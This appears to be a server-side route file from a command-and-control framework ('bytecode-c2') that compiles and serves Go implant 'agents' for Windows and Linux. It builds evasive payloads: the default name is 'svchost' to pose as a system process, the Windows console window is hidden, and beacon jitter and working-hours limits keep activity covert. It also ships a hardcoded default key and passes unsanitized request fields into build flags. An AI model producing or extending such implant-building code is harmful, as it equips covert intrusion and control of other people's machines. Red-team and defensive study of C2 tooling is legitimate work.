const express = require('express');
const router = express.Router();
const { execFile } = require('child_process');
const path = require('path');
const fs = require('fs');
const { v4: uuidv4 } = require('uuid');
const crypto = require('crypto');
const { verifyToken } = require('../middleware/auth');
const { PSK } = require('../config/crypto');

// Directory for generated payloads (writable userData/data/payloads in Electron prod)
const PAYLOAD_DIR = process.env.PAYLOAD_DIR || (
  process.env.DB_PATH
    ? path.join(path.dirname(process.env.DB_PATH), 'payloads')
    : path.join(__dirname, '../../payloads')
);
if (!fs.existsSync(PAYLOAD_DIR)) {
  fs.mkdirSync(PAYLOAD_DIR, { recursive: true });
}

/**
 * GET /api/payloads/config
 * Returns non-secret server payload defaults (PSK fingerprint)
 */
router.get('/config', verifyToken, (req, res) => {
  const pskFingerprint = crypto.createHash('sha256').update(PSK).digest('hex').slice(0, 12);
  res.json({
    pskFingerprint,
    isDefaultPsk: PSK === 'bytecode-c2-project-secret-key!!',
  });
});

/**
 * POST /api/payloads/generate
 * Triggers a Go build for a new agent
 */
router.post('/generate', verifyToken, async (req, res) => {
  const { 
    serverUrls, 
    serverUrl,
    platform = 'windows',
    showGui, 
    interval = 10, 
    jitter = 15,
    psk,
    discoveryUrl,
    agentName = 'svchost',
    workHours
  } = req.body;

  const targetOs = platform === 'linux' ? 'linux' : 'windows';
  const finalUrls = serverUrls || serverUrl;

  if (!finalUrls) {
    return res.status(400).json({ 
      error: 'Server URLs are required', 
      received_keys: Object.keys(req.body) 
    });
  }

  const payloadId = uuidv4();
  // Ensure we use the custom name if provided, otherwise a default
  const baseName = agentName.replace(/[^a-zA-Z0-9_-]/g, '') || 'bytecode-agent';
  const ext = targetOs === 'windows' ? '.exe' : '';
  const outputName = `${baseName}-${payloadId.slice(0, 8)}${ext}`;
  const outputPath = path.join(PAYLOAD_DIR, outputName);
  
  // Path to the agent source
  const agentSourceDir = path.join(__dirname, '../../../agent');
  if (!fs.existsSync(agentSourceDir)) {
    return res.status(500).json({ error: `Agent source directory not found at ${agentSourceDir}` });
  }
  
  // Calculate BeaconMax based on jitter %
  const beaconMin = parseInt(interval);
  const beaconMax = Math.ceil(beaconMin + (beaconMin * (parseInt(jitter) / 100)));

  // Construct the go build command
  let ldflags = `-X 'bytecode-agent/internal/config.DefaultServerURL=${finalUrls}'`;
  ldflags += ` -X 'bytecode-agent/internal/config.DefaultBeaconMin=${beaconMin}'`;
  ldflags += ` -X 'bytecode-agent/internal/config.DefaultBeaconMax=${beaconMax}'`;
  
  if (psk) {
    ldflags += ` -X 'bytecode-agent/internal/config.DefaultEncryptionKey=${psk}'`;
  }
  
  if (discoveryUrl) {
    ldflags += ` -X 'bytecode-agent/internal/config.DefaultDiscoveryURL=${discoveryUrl}'`;
  }

  if (workHours && workHours.enabled) {
    ldflags += ` -X 'bytecode-agent/internal/config.DefaultWorkHoursEnabled=true'`;
    ldflags += ` -X 'bytecode-agent/internal/config.DefaultWorkHoursStart=${workHours.start}'`;
    ldflags += ` -X 'bytecode-agent/internal/config.DefaultWorkHoursEnd=${workHours.end}'`;
  }
  
  if (showGui) {
    ldflags += ` -X 'bytecode-agent/internal/config.DebugMode=true'`;
  } else if (targetOs === 'windows') {
    ldflags += ` -H=windowsgui`;
  }

  const goArgs = ['build', `-ldflags=${ldflags}`, '-o', outputPath, './cmd/agent'];
  const buildEnv = {
    ...process.env,
    GOOS: targetOs,
    GOARCH: 'amd64',
    CGO_ENABLED: '0',
  };

  console.log(`[PAYLOAD] Generating: ${outputName} (${targetOs}/amd64) for ${finalUrls} (GUI: ${showGui})`);

  execFile('go', goArgs, { cwd: agentSourceDir, env: buildEnv }, (error, stdout, stderr) => {
    if (error) {
      const detail = error.code === 'ENOENT'
        ? 'Go compiler (go) not found on PATH. Install Go to use Payload Builder.'
        : (stderr || error.message || '').trim();
      console.error(`[PAYLOAD] Build error: ${detail}`);
      return res.status(500).json({ 
        error: detail ? `Build failed: ${detail}` : 'Build failed', 
        details: stderr 
      });
    }

    console.log(`[PAYLOAD] Build successful: ${outputName}`);
    res.json({ 
      success: true, 
      downloadUrl: `/api/payloads/download/${outputName}`,
      filename: outputName,
      showGui: showGui
    });
  });
});

/**
 * GET /api/payloads/download/:filename
 * Downloads a generated payload
 */
router.get('/download/:filename', verifyToken, (req, res) => {
  const safeFilename = path.basename(req.params.filename);
  const filePath = path.join(PAYLOAD_DIR, safeFilename);

  if (!fs.existsSync(filePath)) {
    return res.status(404).json({ error: 'File not found' });
  }

  res.download(filePath);
});

module.exports = router;
